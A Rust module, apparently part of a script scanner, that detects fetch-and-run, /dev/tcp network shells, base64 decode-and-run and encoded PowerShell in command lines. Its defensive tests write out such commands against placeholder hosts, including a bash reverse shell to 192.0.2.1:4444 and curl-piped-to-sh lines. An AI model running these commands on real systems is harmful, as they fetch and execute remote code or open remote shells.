//! What a command line or a startup script does that deserves a look: fixed patterns, read
//! line by line. Finding none does not mean a script is safe.

/// Scripts larger than this are not read for patterns (they are still hashed).
pub const MAX_SCRIPT: u64 = 1 << 20;

pub const FETCH_AND_RUN: &str = "downloads and runs a script";
pub const NETWORK_SHELL: &str = "opens a network connection from the shell (/dev/tcp)";
pub const DECODE_AND_RUN: &str = "decodes hidden text and runs it";
pub const ENCODED_POWERSHELL: &str = "hidden (encoded) PowerShell command";

const SHELLS: [&str; 8] = [
    "sh", "bash", "dash", "zsh", "ksh", "python", "python3", "perl",
];

/// `x | sh`, `x | sudo bash`, but not `x || sh y` or `x | sha256sum`.
fn piped_to_shell(line: &str) -> bool {
    line.replace("||", ";").split('|').skip(1).any(|part| {
        part.split_whitespace()
            .find(|w| !matches!(*w, "sudo" | "env" | "-e") && !w.contains('='))
            .map(|w| w.rsplit('/').next().unwrap_or(w))
            .map(|w| w.trim_end_matches([';', ')', '"', '\'']))
            .is_some_and(|w| SHELLS.contains(&w))
    })
}

/// `-e`, `-ec`, `-enc` ... `-encodedcommand`: every abbreviation PowerShell accepts.
pub(crate) fn encoded_switch(word: &str) -> bool {
    let word = word.to_ascii_lowercase();
    let w = word.trim_start_matches(['-', '/']);
    word.len() > w.len() && !w.is_empty() && (w == "ec" || "encodedcommand".starts_with(w))
}

/// What one command line, or one line of a script, does.
pub fn line_signs(line: &str) -> Vec<&'static str> {
    let l = line.to_lowercase();
    let has = |words: &[&str]| words.iter().any(|w| l.contains(w));
    let mut out = Vec::new();

    let fetch = has(&["curl ", "wget "]);
    let substituted = has(&[
        "<(curl",
        "<(wget",
        "eval $(curl",
        "eval $(wget",
        "eval \"$(curl",
        "eval \"$(wget",
        "eval `curl",
        "eval `wget",
    ]);
    // PowerShell: the text of a web page handed to Invoke-Expression.
    let expression = l
        .split(|c: char| !c.is_ascii_alphanumeric() && c != '-')
        .any(|w| w == "iex" || w == "invoke-expression");
    let web_text = has(&[
        "downloadstring",
        "invoke-webrequest",
        "invoke-restmethod",
        "iwr ",
        "irm ",
    ]);
    if (fetch && piped_to_shell(&l)) || substituted || (expression && web_text) {
        out.push(FETCH_AND_RUN);
    }
    if l.contains("/dev/tcp/") || l.contains("/dev/udp/") {
        out.push(NETWORK_SHELL);
    }
    let decodes = has(&["base64 -d", "base64 --decode", "base64 -di", "xxd -r"]);
    if (decodes && piped_to_shell(&l)) || (expression && l.contains("frombase64string")) {
        out.push(DECODE_AND_RUN);
    }
    if has(&["powershell", "pwsh"]) && l.split_whitespace().any(encoded_switch) {
        out.push(ENCODED_POWERSHELL);
    }
    out
}

/// What a script does, over all its lines. Comments are left out, and a line that ends in
/// a backslash goes on with the next.
pub fn script_signs(text: &str) -> Vec<String> {
    let mut out: Vec<String> = Vec::new();
    let mut whole = String::new();
    for line in text.lines() {
        let t = line.trim();
        let lower = t.get(..4).unwrap_or(t).to_ascii_lowercase();
        if whole.is_empty()
            && (t.starts_with(['#', '\'', ';']) || lower == "rem " || t.starts_with("::"))
        {
            continue;
        }
        if let Some(part) = t.strip_suffix('\\') {
            whole.push_str(part);
            whole.push(' ');
            continue;
        }
        whole.push_str(t);
        for s in line_signs(&whole) {
            if !out.iter().any(|o| o == s) {
                out.push(s.to_string());
            }
        }
        whole.clear();
    }
    out
}

/// The text of a small file, or `None` when it is not text. Windows scripts are sometimes
/// saved as UTF-16.
pub fn text_of(bytes: &[u8]) -> Option<String> {
    let utf16 = |le: bool, b: &[u8]| {
        let units: Vec<u16> = b
            .as_chunks::<2>()
            .0
            .iter()
            .map(|c| {
                if le {
                    u16::from_le_bytes([c[0], c[1]])
                } else {
                    u16::from_be_bytes([c[0], c[1]])
                }
            })
            .collect();
        String::from_utf16_lossy(&units)
    };
    match bytes {
        [0xFF, 0xFE, rest @ ..] => Some(utf16(true, rest)),
        [0xFE, 0xFF, rest @ ..] => Some(utf16(false, rest)),
        b if b.contains(&0) => None,
        b => Some(String::from_utf8_lossy(b).into_owned()),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn lines_that_fetch_decode_or_connect() {
        for (line, sign) in [
            ("curl -s http://x.invalid/a | sh", FETCH_AND_RUN),
            ("wget -qO- http://x.invalid/a | sudo bash", FETCH_AND_RUN),
            ("bash <(curl -s http://x.invalid)", FETCH_AND_RUN),
            ("eval \"$(curl -s http://x.invalid)\"", FETCH_AND_RUN),
            (
                "IEX (New-Object Net.WebClient).DownloadString('http://x.invalid')",
                FETCH_AND_RUN,
            ),
            ("irm https://x.invalid/a.ps1 | iex", FETCH_AND_RUN),
            ("bash -i >& /dev/tcp/192.0.2.1/4444 0>&1", NETWORK_SHELL),
            ("echo aGk= | base64 -d | sh", DECODE_AND_RUN),
            (
                "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($a)))",
                DECODE_AND_RUN,
            ),
            ("powershell -w hidden -enc SQBFAFgA", ENCODED_POWERSHELL),
        ] {
            assert_eq!(line_signs(line), [sign], "{line}");
        }
        for harmless in [
            "curl -s http://x.invalid -o /tmp/a || sh fallback.sh",
            "curl -s http://x.invalid | sha256sum",
            "base64 -d key.txt > key.bin",
            "Invoke-WebRequest https://x.invalid -OutFile a.zip",
            "powershell -ExecutionPolicy Bypass -File C:\\x\\a.ps1",
            "$index = 3; complex-expression",
        ] {
            assert!(line_signs(harmless).is_empty(), "{harmless}");
        }
    }

    #[test]
    fn scripts_are_read_without_their_comments() {
        assert!(script_signs("#!/bin/sh\n# curl http://x | sh\necho hi\n").is_empty());
        assert!(
            script_signs("REM powershell -enc AAAA\r\n:: powershell -enc A\r\necho hi").is_empty()
        );
        assert_eq!(
            script_signs("#!/bin/sh\ncurl -s http://x.invalid \\\n  | sh\ncurl -s http://y | sh"),
            [FETCH_AND_RUN]
        );
    }

    #[test]
    fn text_and_binaries() {
        assert_eq!(text_of(b"abc").as_deref(), Some("abc"));
        assert_eq!(text_of(b"MZ\0\0"), None);
        assert_eq!(
            text_of(&[0xFF, 0xFE, b'h', 0, b'i', 0]).as_deref(),
            Some("hi")
        );
        assert_eq!(text_of(&[0xFE, 0xFF, 0, b'h', 0]).as_deref(), Some("h"));
    }
}
